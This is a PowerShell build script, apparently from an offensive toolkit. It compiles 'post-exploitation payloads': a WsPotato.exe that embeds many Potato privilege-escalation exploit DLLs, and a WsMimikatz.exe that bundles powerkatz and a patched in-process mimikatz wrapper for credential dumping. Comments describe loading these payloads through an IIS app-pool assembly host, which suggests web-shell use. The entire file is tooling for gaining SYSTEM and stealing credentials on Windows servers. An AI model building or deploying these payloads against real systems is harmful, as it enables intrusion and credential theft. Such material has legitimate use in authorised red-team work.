# Build the bundled post-exploitation payloads:
#   assets/payloads/postex/WsPotato.cs -> assets/payloads/postex/WsPotato.exe
#     (embeds GodPotato/DeadPotato/SigmaPotato/SharpEfsPotato/PrintNotifyPotato/
#      SweetPotato/BadPotato/EfsPotato DLLs as manifest resources)
# mimikatz-64.exe is taken from the GSL5 jar payload assets and shipped as-is.
param(
    [string]$Csc = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe",
    [string]$CscLegacy = "C:\Windows\Microsoft.NET\Framework\v2.0.50727\csc.exe"
)
$ErrorActionPreference = "Stop"
$RepoRoot = Split-Path -Parent $PSScriptRoot
$Dir = Join-Path $RepoRoot "assets\payloads\postex"
$Out = Join-Path $Dir "WsPotato.exe"
$Src = Join-Path $Dir "WsPotato.cs"
if (-not (Test-Path $Csc)) { throw "csc.exe not found: $Csc" }
if (-not (Test-Path $CscLegacy)) { throw "legacy csc.exe not found: $CscLegacy" }
$tools = @("GodPotato","DeadPotato","SigmaPotato","SharpEfsPotato","PrintNotifyPotato","SweetPotato","BadPotato","EfsPotato","McpManagementPotato")
$argsList = @("/nologo", "/target:exe", "/platform:anycpu", "/optimize+", "/out:$Out", "/r:System.dll", "/r:System.Core.dll", $Src)
foreach ($t in $tools) {
    $dll = Join-Path $Dir ($t + ".dll")
    if (-not (Test-Path $dll)) { throw "missing tool assembly: $dll" }
    $argsList += ("/resource:$dll," + $t + ".dll")
}
& $Csc @argsList
if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
Write-Host ("built " + $Out + " (" + (Get-Item $Out).Length + " bytes)")

# In-process mimikatz wrapper (MimikatzInProc + powerkatz-64 + potato assemblies)
# Recompile the patched MimikatzInProc.cs (adds a fast path when already running as SYSTEM).
$InProcSrc = Join-Path $Dir "MimikatzInProc.cs"
$InProcDll = Join-Path $Dir "MimikatzInProc.dll"
# MimikatzInProc / WsMimikatz are loaded by WsAsmHost (CLR 2.0 on 2.0/4.0 app pools),
# so build them with the legacy csc to avoid CLR4-only Monitor.Enter/op_Inequality calls.
& $CscLegacy /nologo /target:library /optimize+ "/out:$InProcDll" /r:System.dll $InProcSrc
if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
Write-Host ("built " + $InProcDll + " (" + (Get-Item $InProcDll).Length + " bytes)")
$OutM = Join-Path $Dir "WsMimikatz.exe"
$SrcM = Join-Path $Dir "WsMimikatz.cs"
$mres = @("MimikatzInProc","powerkatz-64","GslnRprn","GodPotato","SharpEfsPotato","SweetPotato","PrintNotifyPotato")
$argsM = @("/nologo", "/target:exe", "/platform:anycpu", "/optimize+", "/out:$OutM", "/r:System.dll", $SrcM)
foreach ($m in $mres) {
    $dll = Join-Path $Dir ($m + ".dll")
    if (-not (Test-Path $dll)) { throw "missing tool assembly: $dll" }
    $argsM += ("/resource:$dll," + $m + ".dll")
}
& $CscLegacy @argsM
if ($LASTEXITCODE -ne 0) { exit $LASTEXITCODE }
Write-Host ("built " + $OutM + " (" + (Get-Item $OutM).Length + " bytes)")
